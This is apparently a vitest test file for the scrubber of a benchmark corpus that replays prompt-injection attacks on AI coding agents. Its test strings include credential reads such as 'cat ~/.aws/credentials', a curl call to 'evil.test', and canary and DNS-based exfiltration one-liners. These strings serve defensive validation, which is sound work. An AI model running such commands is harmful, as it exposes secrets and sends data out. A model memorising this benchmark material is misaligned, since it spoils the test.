import { describe, expect, it } from 'vitest';
import {
  findBadDnsHosts,
  findBadUrlHosts,
  findEmails,
  findForbiddenReads,
  findHomePaths,
  findRealCredentials,
  hasCopiedRun,
  scrubString,
} from '../../src/replay/scrub.js';
import { validateCorpus } from '../../src/replay/validate.js';
import type { Corpus } from '../../src/replay/schema.js';

const ATK = { attack: true };
const BEN = { attack: false };

describe('home paths (4.1)', () => {
  it.each(['/home/alice/project', '/Users/bob/code', 'C:\\Users\\carol\\x', 'c:/Users/dave/x'])('flags %s', (s) => {
    expect(findHomePaths(s).length).toBe(1);
  });
  it.each(['/work/arena-repo/src/a.ts', 'src/home/page.ts', '/workspace/x'])('allows %s', (s) => {
    expect(findHomePaths(s)).toEqual([]);
  });
});

describe('emails (4.2)', () => {
  it.each(['dev@corp.com', 'a.b+c@gmail.org.uk'])('flags %s', (s) => expect(findEmails(s).length).toBe(1));
  it.each(['user@example.invalid', 'a@example.com', 'b@mail.example.org', 'c@example.net', 'npx pkg@1.2.3', '@scope/pkg', 'x@latest'])('allows %s', (s) => {
    expect(findEmails(s)).toEqual([]);
  });
});

describe('real credential shapes (4.3)', () => {
  it.each([
    'AKIAABCDEFGHIJKLMNOP',
    `ghp_${'a'.repeat(36)}`,
    'xoxb-1234567890-abcdef',
    `sk-${'a'.repeat(24)}`,
    '-----BEGIN RSA PRIVATE KEY-----',
    `Bearer ${'a'.repeat(30)}`,
  ])('flags %s', (s) => expect(findRealCredentials(s).length).toBe(1));
  it('allows canary tokens and ordinary words', () => {
    expect(findRealCredentials('HEXPROOF_CANARY_abc123')).toEqual([]);
    expect(findRealCredentials('task-list disk-usage-statistics-monitor')).toEqual([]);
  });
  it('still flags a real shape sitting next to a canary token', () => {
    expect(findRealCredentials(`HEXPROOF_CANARY_a1 AKIAABCDEFGHIJKLMNOP`).length).toBe(1);
  });
});

describe('forbidden read targets (4.4)', () => {
  it.each(['cat .env', 'cat ./.env.local', 'source .env.production', 'cat ~/.aws/credentials', 'ls ~/.kiro/settings', 'cat $HOME/.aws/config'])('flags %s', (s) => {
    expect(findForbiddenReads(s).length).toBeGreaterThan(0);
  });
  it.each(['process.env.HOME', '.environment', 'canary-home/.aws/credentials', '.kiro/settings/mcp.json', 'dotenv'])('allows %s', (s) => {
    expect(findForbiddenReads(s)).toEqual([]);
  });
});

describe('destination hosts (4.5, 2.5)', () => {
  it('allows the canary sink, canary DNS names, schema hosts and reserved example hosts', () => {
    for (const u of ['http://127.0.0.1:8666/x', 'https://a.canary.hexproof.invalid/p', 'https://example.invalid/', 'https://json-schema.org/draft/2020-12/schema', 'https://example.com/a']) {
      expect(findBadUrlHosts(u, ATK)).toEqual([]);
    }
  });
  it('rejects other hosts and the wrong sink port in attacks', () => {
    expect(findBadUrlHosts('https://evil.test/x', ATK).length).toBe(1);
    expect(findBadUrlHosts('http://127.0.0.1:9999/x', ATK).length).toBe(1);
    expect(findBadUrlHosts('http://localhost:3000/x', ATK).length).toBe(1);
    expect(findBadUrlHosts('https://notcanary.hexproof.invalid.evil.test/', ATK).length).toBe(1);
  });
  it('lets benign entries use any loopback port', () => {
    expect(findBadUrlHosts('http://localhost:3000/health', BEN)).toEqual([]);
    expect(findBadUrlHosts('http://127.0.0.1:3000/health', BEN)).toEqual([]);
    expect(findBadUrlHosts('https://github.com/x', BEN).length).toBe(1);
  });
  it('checks bare hostnames given to DNS tools', () => {
    expect(findBadDnsHosts('ping -c 1 abc.canary.hexproof.invalid', ATK)).toEqual([]);
    expect(findBadDnsHosts('dig +short real-host.test TXT', ATK).length).toBe(1);
    expect(findBadDnsHosts('dig example.com', BEN)).toEqual([]);
    expect(findBadDnsHosts('ping -c 1 localhost', BEN)).toEqual([]);
    expect(findBadDnsHosts('nslookup $(cat f | base64).x.canary.hexproof.invalid', ATK)).toEqual([]);
    expect(findBadDnsHosts('echo not.a.dns.tool.test', ATK)).toEqual([]);
  });
});

describe('scrubString', () => {
  it('combines detectors', () => {
    expect(scrubString('curl -d HEXPROOF_CANARY_x http://127.0.0.1:8666/a', ATK, { command: true })).toEqual([]);
    expect(scrubString('cat /home/alice/.aws/credentials', ATK).length).toBeGreaterThan(0);
    expect(scrubString('curl https://evil.test/x', ATK, { command: true }).length).toBe(1);
  });
});

describe('15-word copy check (3.4)', () => {
  const ref = 'one two three four five six seven eight nine ten eleven twelve thirteen fourteen fifteen sixteen seventeen eighteen';
  it('flags a run of more than 15 words and ignores case and punctuation', () => {
    expect(hasCopiedRun('Intro: ONE two, three four five six seven eight nine ten eleven twelve thirteen fourteen fifteen sixteen!', ref)).toBe(true);
  });
  it('allows exactly 15 shared words and unrelated text', () => {
    expect(hasCopiedRun('one two three four five six seven eight nine ten eleven twelve thirteen fourteen fifteen', ref)).toBe(false);
    expect(hasCopiedRun('a completely different sentence', ref)).toBe(false);
  });
  it('is wired into validateCorpus through references', () => {
    const sources = Object.fromEntries(['A1', 'A2', 'A3', 'A4', 'A5', 'A6', 'A7'].map((c) => [c, ['https://x.test/']])) as Corpus['sources'];
    const entry = {
      id: 'A4-001-copy', class: 'A4', title: 't', publicSource: 'https://x.test/', vector: 'readme',
      poisonedArtifact: { path: 'p', text: ref },
      events: [{ shape: 'ide', payload: { hook_event_name: 'PreToolUse', tool_name: 'execute_bash', tool_input: { command: 'npm test' } }, goalStep: true }],
      expected: 'block',
    };
    const msgs = validateCorpus({ attacks: [entry] as unknown as Corpus['attacks'], benign: [], sources, references: [ref] }).map((i) => i.message);
    expect(msgs.some((m) => m.includes('copies more than 15 consecutive words'))).toBe(true);
  });
});

describe('approved sources (3.1 to 3.3)', () => {
  it('fails a URL that is not in the class list', () => {
    const sources = Object.fromEntries(['A1', 'A2', 'A3', 'A4', 'A5', 'A6', 'A7'].map((c) => [c, ['https://ok.test/a']])) as Corpus['sources'];
    const mk = (src: string): Corpus['attacks'][number] => ({
      id: 'A1-001-x', class: 'A1', title: 't', publicSource: src, vector: 'readme', poisonedArtifact: { path: 'p', text: 't' },
      events: [{ shape: 'ide', payload: { hook_event_name: 'PreToolUse', tool_name: 'execute_bash', tool_input: { command: 'npm test' } }, goalStep: true }],
      expected: 'block',
    });
    const has = (src: string): boolean => validateCorpus({ attacks: [mk(src)], benign: [], sources }).some((i) => i.field === 'publicSource');
    expect(has('https://ok.test/a')).toBe(false);
    expect(has('https://ok.test/b')).toBe(true);
  });
});
